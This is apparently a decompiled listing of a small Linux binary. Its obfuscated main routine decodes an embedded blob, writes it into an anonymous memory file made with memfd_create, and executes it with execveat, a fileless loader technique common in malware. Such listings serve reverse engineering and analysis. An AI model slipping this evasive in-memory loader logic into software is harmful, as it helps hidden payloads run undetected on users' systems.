// --- Function: .init_proc ---
__int64 (**init_proc())(void)
{
  __int64 (**result)(void); // rax

  result = &_gmon_start__;
  if ( &_gmon_start__ )
    return (__int64 (**)(void))_gmon_start__();
  return result;
}


// --- Function: sub_1020 ---
void sub_1020()
{
  JUMPOUT(0LL);
}


// --- Function: .write ---
// attributes: thunk
ssize_t write(int fd, const void *buf, size_t n)
{
  return write(fd, buf, n);
}


// --- Function: .calloc ---
// attributes: thunk
void *calloc(size_t nmemb, size_t size)
{
  return calloc(nmemb, size);
}


// --- Function: .syscall ---
// attributes: thunk
__int64 syscall(__int64 sysno, ...)
{
  return syscall(sysno);
}


// --- Function: .memcpy ---
// attributes: thunk
void *memcpy(void *dest, const void *src, size_t n)
{
  return memcpy(dest, src, n);
}


// --- Function: .fchmod ---
// attributes: thunk
int fchmod(int fd, __mode_t mode)
{
  return fchmod(fd, mode);
}


// --- Function: __cxa_finalize ---
// attributes: thunk
int __fastcall _cxa_finalize(void *a1)
{
  return __cxa_finalize(a1);
}


// --- Function: start ---
// positive sp value has been detected, the output may be wrong!
void __fastcall __noreturn start(__int64 a1, __int64 a2, void (*a3)(void))
{
  __int64 v3; // rax
  int v4; // esi
  __int64 v5; // [rsp-8h] [rbp-8h] BYREF
  char *retaddr; // [rsp+0h] [rbp+0h] BYREF

  v4 = v5;
  v5 = v3;
  _libc_start_main((int (__fastcall *)(int, char **, char **))main, v4, &retaddr, 0LL, 0LL, a3, &v5);
  __halt();
}


// --- Function: sub_10C0 ---
int (__fastcall **sub_10C0())(int (__fastcall *main)(int, char **, char **), int argc, char **ubp_av, void (*init)(void), void (*fini)(void), void (*rtld_fini)(void), void *stack_end)
{
  return &_libc_start_main;
}


// --- Function: sub_10F0 ---
__int64 sub_10F0()
{
  return 0LL;
}


// --- Function: sub_1130 ---
int (__fastcall **sub_1130())(int (__fastcall *main)(int, char **, char **), int argc, char **ubp_av, void (*init)(void), void (*fini)(void), void (*rtld_fini)(void), void *stack_end)
{
  int (__fastcall **result)(int (__fastcall *)(int, char **, char **), int, char **, void (*)(void), void (*)(void), void (*)(void), void *); // rax

  if ( !byte_B7E03E )
  {
    if ( &__cxa_finalize )
      _cxa_finalize(off_B7E030);
    result = sub_10C0();
    byte_B7E03E = 1;
  }
  return result;
}


// --- Function: sub_1170 ---
// attributes: thunk
__int64 sub_1170()
{
  return sub_10F0();
}


// --- Function: main ---
__int64 __fastcall main(int a1, char **a2, char **a3)
{
  int v3; // ecx
  int v4; // ebx
  char *v5; // r13
  unsigned __int64 v6; // r14
  int v7; // er12
  char *v8; // rbp
  int v9; // er15
  bool v10; // zf
  int v11; // eax
  int v12; // ecx
  int v13; // eax
  ssize_t v14; // rax
  bool v15; // sf
  int v16; // eax
  bool v17; // cc
  int v18; // eax
  int v19; // ecx
  int v20; // eax
  int v21; // eax
  int v22; // eax
  int v23; // eax
  int v24; // eax
  int v26; // [rsp+0h] [rbp-1288h]
  int v27; // [rsp+4h] [rbp-1284h]
  int v28; // [rsp+8h] [rbp-1280h]
  unsigned int v29; // [rsp+Ch] [rbp-127Ch]
  int v30; // [rsp+10h] [rbp-1278h]
  int v31; // [rsp+14h] [rbp-1274h]
  int fd; // [rsp+18h] [rbp-1270h]
  int v33; // [rsp+1Ch] [rbp-126Ch]
  size_t v34; // [rsp+20h] [rbp-1268h]
  char *v35; // [rsp+28h] [rbp-1260h]
  unsigned __int64 v36; // [rsp+30h] [rbp-1258h]
  char *v37; // [rsp+38h] [rbp-1250h]
  size_t n; // [rsp+40h] [rbp-1248h]
  char *v39; // [rsp+48h] [rbp-1240h]
  size_t v40; // [rsp+50h] [rbp-1238h]
  unsigned int v41; // [rsp+5Ch] [rbp-122Ch]
  __int64 v42; // [rsp+60h] [rbp-1228h]
  char *v43; // [rsp+68h] [rbp-1220h]
  size_t v44; // [rsp+70h] [rbp-1218h]
  char *v45; // [rsp+78h] [rbp-1210h]
  unsigned __int64 v46; // [rsp+80h] [rbp-1208h]
  char *v47; // [rsp+88h] [rbp-1200h]
  void *dest; // [rsp+90h] [rbp-11F8h]
  __int64 v49; // [rsp+98h] [rbp-11F0h]
  char *v50; // [rsp+A0h] [rbp-11E8h]
  size_t v51; // [rsp+A8h] [rbp-11E0h]
  char *v52; // [rsp+B0h] [rbp-11D8h]
  size_t v53; // [rsp+B8h] [rbp-11D0h]
  char *v54; // [rsp+C0h] [rbp-11C8h]
  char *v55; // [rsp+C8h] [rbp-11C0h]
  size_t v56; // [rsp+D0h] [rbp-11B8h]
  char *v57; // [rsp+D8h] [rbp-11B0h]
  unsigned __int64 v58; // [rsp+E0h] [rbp-11A8h]
  char *v59; // [rsp+E8h] [rbp-11A0h]
  size_t v60; // [rsp+F0h] [rbp-1198h]
  char *v61; // [rsp+F8h] [rbp-1190h]
  unsigned __int64 v62; // [rsp+100h] [rbp-1188h]
  int v63; // [rsp+10Ch] [rbp-117Ch]
  int v64; // [rsp+110h] [rbp-1178h]
  int v65; // [rsp+114h] [rbp-1174h]
  int v66; // [rsp+118h] [rbp-1170h]
  int v67; // [rsp+11Ch] [rbp-116Ch]
  int v68; // [rsp+120h] [rbp-1168h]
  int v69; // [rsp+124h] [rbp-1164h]
  int v70; // [rsp+128h] [rbp-1160h]
  int v71; // [rsp+12Ch] [rbp-115Ch]
  __int64 v72; // [rsp+148h] [rbp-1140h]
  size_t v73; // [rsp+150h] [rbp-1138h]
  char *v74; // [rsp+158h] [rbp-1130h]
  size_t v75; // [rsp+160h] [rbp-1128h]
  char *v76; // [rsp+168h] [rbp-1120h]
  unsigned __int64 v77; // [rsp+170h] [rbp-1118h]
  char *v78; // [rsp+178h] [rbp-1110h]
  size_t v79; // [rsp+180h] [rbp-1108h]
  char *v80; // [rsp+188h] [rbp-1100h]
  unsigned __int64 v81; // [rsp+190h] [rbp-10F8h]
  char *v82; // [rsp+198h] [rbp-10F0h]
  size_t v83; // [rsp+1A0h] [rbp-10E8h]
  char *v84; // [rsp+1A8h] [rbp-10E0h]
  char *v85; // [rsp+1B0h] [rbp-10D8h]
  unsigned __int64 v86; // [rsp+1B8h] [rbp-10D0h]
  char *v87; // [rsp+1C0h] [rbp-10C8h]
  size_t v88; // [rsp+1C8h] [rbp-10C0h]
  char *v89; // [rsp+1D0h] [rbp-10B8h]
  char *v90; // [rsp+1E0h] [rbp-10A8h]
  unsigned __int64 v91; // [rsp+1E8h] [rbp-10A0h]
  __int64 v92; // [rsp+1F0h] [rbp-1098h]
  void *v93; // [rsp+1F8h] [rbp-1090h]
  void *v94; // [rsp+200h] [rbp-1088h]
  char *v95; // [rsp+208h] [rbp-1080h]
  unsigned __int64 v96; // [rsp+210h] [rbp-1078h]
  char *v97; // [rsp+218h] [rbp-1070h]
  size_t v98; // [rsp+220h] [rbp-1068h]
  char *v99; // [rsp+228h] [rbp-1060h]
  size_t v100; // [rsp+230h] [rbp-1058h]
  char *v101; // [rsp+238h] [rbp-1050h]
  size_t v102; // [rsp+240h] [rbp-1048h]
  char *buf; // [rsp+248h] [rbp-1040h]
  char v104[4152]; // [rsp+250h] [rbp-1038h] BYREF

  fd = syscall(319LL, &unk_B7E038, 0LL);
  v26 = 1611512270;
  v3 = -593335976;
  if ( a1 > 0 )
    v3 = 766451209;
  v63 = v3;
  v4 = v64;
  v50 = v90;
  v29 = v41;
  v49 = v92;
  dest = v93;
  v42 = v72;
  v5 = v95;
  v6 = v91;
  v33 = v65;
  v51 = v73;
  v52 = v74;
  v53 = v75;
  v54 = v76;
  v55 = v89;
  v56 = v88;
  v57 = v87;
  v58 = v86;
  v47 = v85;
  v27 = v66;
  v36 = v77;
  v37 = v78;
  v7 = v67;
  v34 = v79;
  v35 = v80;
  v43 = v84;
  v44 = v83;
  v30 = v69;
  v45 = v82;
  v46 = v81;
  v31 = v68;
  v8 = buf;
  n = v102;
  v9 = v71;
  v39 = v101;
  v40 = v100;
  v28 = v70;
  v59 = v99;
  v60 = v98;
  v61 = v97;
  v62 = v96;
  while ( 1 )
  {
    while ( 1 )
    {
      while ( 1 )
      {
        while ( v26 > 655525647 )
        {
          if ( v26 <= 1611512269 )
          {
            if ( v26 <= 846510887 )
            {
              if ( v26 == 655525648 )
              {
                v26 = 1965454758;
                v7 = 1745018941;
                v35 = v8;
                v34 = n;
                v37 = v50;
                v36 = v6;
LABEL_69:
                v27 = v28;
              }
              else if ( v26 == 766451209 )
              {
                memcpy(dest, a2, 8LL * (unsigned int)a1);
                v26 = -593335976;
              }
              else
              {
                v26 = 1819819647;
                v30 = -685500214;
                v31 = 0;
                v46 = v62;
                v45 = v61;
                v44 = v60;
                v43 = v59;
              }
            }
            else if ( v26 > 1358566318 )
            {
              if ( v26 == 1358566319 )
              {
                v26 = 812591004;
              }
              else
              {
                v26 = -407365976;
                v4 = 113;
              }
            }
            else
            {
              if ( v26 == 846510888 )
              {
                v10 = v9 == 1745018941;
                v11 = 233641113;
                v12 = -789129841;
                goto LABEL_5;
              }
              v13 = 233641113;
              if ( v9 == -1094423920 )
                v13 = -1637514088;
              v26 = v13;
              v54 = v8;
              v53 = n;
              v52 = v39;
              v51 = v40;
              v33 = v28;
            }
          }
          else if ( v26 > 1860240798 )
          {
            if ( v26 > 1978128359 )
            {
              if ( v26 != 1978128360 )
              {
                v104[v42] = (16 * v5[2 * v42]) | v5[2 * v42 + 1] & 0xF;
                v10 = ++v42 == v6;
                v11 = 1986262450;
                v12 = 1358566319;
                goto LABEL_5;
              }
              v17 = v9 < 1745018941;
              v18 = 846510888;
              v19 = -323851918;
              goto LABEL_84;
            }
            if ( v26 == 1860240799 )
            {
              v6 = (unsigned __int64)(&unk_B7CC14 - (_UNKNOWN *)v5) >> 1;
              if ( v6 >= 0x1000 )
                v6 = 4096LL;
              v10 = v6 == 0;
              v11 = -1936886776;
              v12 = 812591004;
LABEL_5:
              if ( v10 )
                v11 = v12;
              v26 = v11;
            }
            else
            {
              v26 = 1819819647;
              v31 = v27;
              v46 = v36;
              v45 = v37;
              v30 = v7;
              v44 = v34;
              v43 = v35;
            }
          }
          else if ( v26 > 1799127756 )
          {
            if ( v26 == 1799127757 )
            {
              v10 = fchmod(fd, 0x1C0u) == 0;
              v23 = 66434416;
              if ( v10 )
                v23 = 1769621192;
              v26 = v23;
              v29 = 112;
            }
            else
            {
              v26 = -1623372781;
              v28 = v31;
              v40 = v46;
              v39 = v45;
              v9 = v30;
              n = v44;
              v8 = v43;
            }
          }
          else if ( v26 == 1611512270 )
          {
            v21 = 1799127757;
            if ( fd < 0 )
              v21 = 66434416;
            v26 = v21;
            v29 = 111;
          }
          else
          {
            v26 = -843245000;
            v47 = (char *)&off_2000 + 4;
            v50 = v104;
          }
        }
        if ( v26 > -764477909 )
          break;
        if ( v26 <= -1623372782 )
        {
          if ( v26 == -1936886776 )
          {
            v26 = 1986262450;
            v42 = 0LL;
          }
          else if ( v26 == -1639265984 )
          {
            v94 = calloc(a1 + 1LL, 8uLL);
            dest = v94;
            v22 = -764477908;
            if ( !v94 )
              v22 = -407365976;
            v26 = v22;
            v4 = 114;
            v49 = a1;
          }
          else
          {
            v47 = &v5[2 * v6];
            v20 = 1533268890;
            if ( !v33 )
              v20 = -843245000;
            v26 = v20;
            v58 = v51;
            v57 = v52;
            v56 = v53;
            v55 = v54;
          }
        }
        else if ( v26 > -843245001 )
        {
          if ( v26 == -843245000 )
          {
            v24 = -1639265984;
            if ( v47 < (char *)&unk_B7CC14 )
              v24 = 1860240799;
            v26 = v24;
            v62 = v58;
            v61 = v57;
            v60 = v56;
            v59 = v55;
            v5 = v47;
          }
          else
          {
            v7 = -176004212;
            if ( !v40 )
              v7 = -1094423920;
            v26 = 1965454758;
            v27 = 0;
            v35 = v39;
            v34 = v40;
            v37 = v39;
            v36 = v40;
          }
        }
        else
        {
          if ( v26 == -1623372781 )
          {
            v17 = v9 < -176004212;
            v18 = 1978128360;
            v19 = -36508349;
            goto LABEL_84;
          }
          v14 = write(fd, v8, n);
          v37 = &v8[v14];
          v36 = n - v14;
          v15 = v14 < 0;
          v16 = -1094423920;
          if ( !v15 )
            v16 = 1745018941;
          v26 = 1965454758;
          v27 = -1;
          v35 = v8;
          v34 = n;
          v7 = v16;
        }
      }
      if ( v26 > -307965143 )
        break;
      if ( v26 > -407365977 )
      {
        if ( v26 != -407365976 )
        {
          v10 = v9 == -176004212;
          v11 = 233641113;
          v12 = -1423518997;
          goto LABEL_5;
        }
        v26 = 66434416;
        v29 = v4;
      }
      else if ( v26 == -764477908 )
      {
        v26 = v63;
      }
      else
      {
        *((_QWORD *)v94 + v49) = 0LL;
        syscall(322LL, (unsigned int)fd, &unk_B7CC14, dest, environ, 4096LL);
        v26 = -407365976;
        v4 = 115;
      }
    }
    if ( v26 > 66434415 )
      break;
    if ( v26 == -307965142 )
    {
      v10 = v9 == -685500214;
      v11 = 233641113;
      v12 = 655525648;
      goto LABEL_5;
    }
    v17 = v9 < -685500214;
    v18 = -307965142;
    v19 = 1026548692;
LABEL_84:
    if ( v17 )
      v18 = v19;
    v26 = v18;
  }
  if ( v26 == 233641113 )
  {
    v26 = 1965454758;
    v35 = v8;
    v34 = n;
    v7 = v9;
    v37 = v39;
    v36 = v40;
    goto LABEL_69;
  }
  return v29;
}


// --- Function: sub_1DAB ---
__int64 __fastcall sub_1DAB(__int64 a1, int a2, char a3)
{
  __int64 result; // rax
  __int64 i; // rcx

  if ( a2 > 0 )
  {
    result = (unsigned int)a2;
    for ( i = 0LL; i != a2; *(_BYTE *)(a1 + i++) ^= a3 )
      ;
  }
  return result;
}


// --- Function: sub_1DC0 ---
void __spoils<rdx,rcx,r8,r9,r10,r11,xmm4,xmm5> sub_1DC0()
{
  sub_1DAB((__int64)&unk_B7E038, 6, 191);
}


// --- Function: .term_proc ---
void term_proc()
{
  ;
}


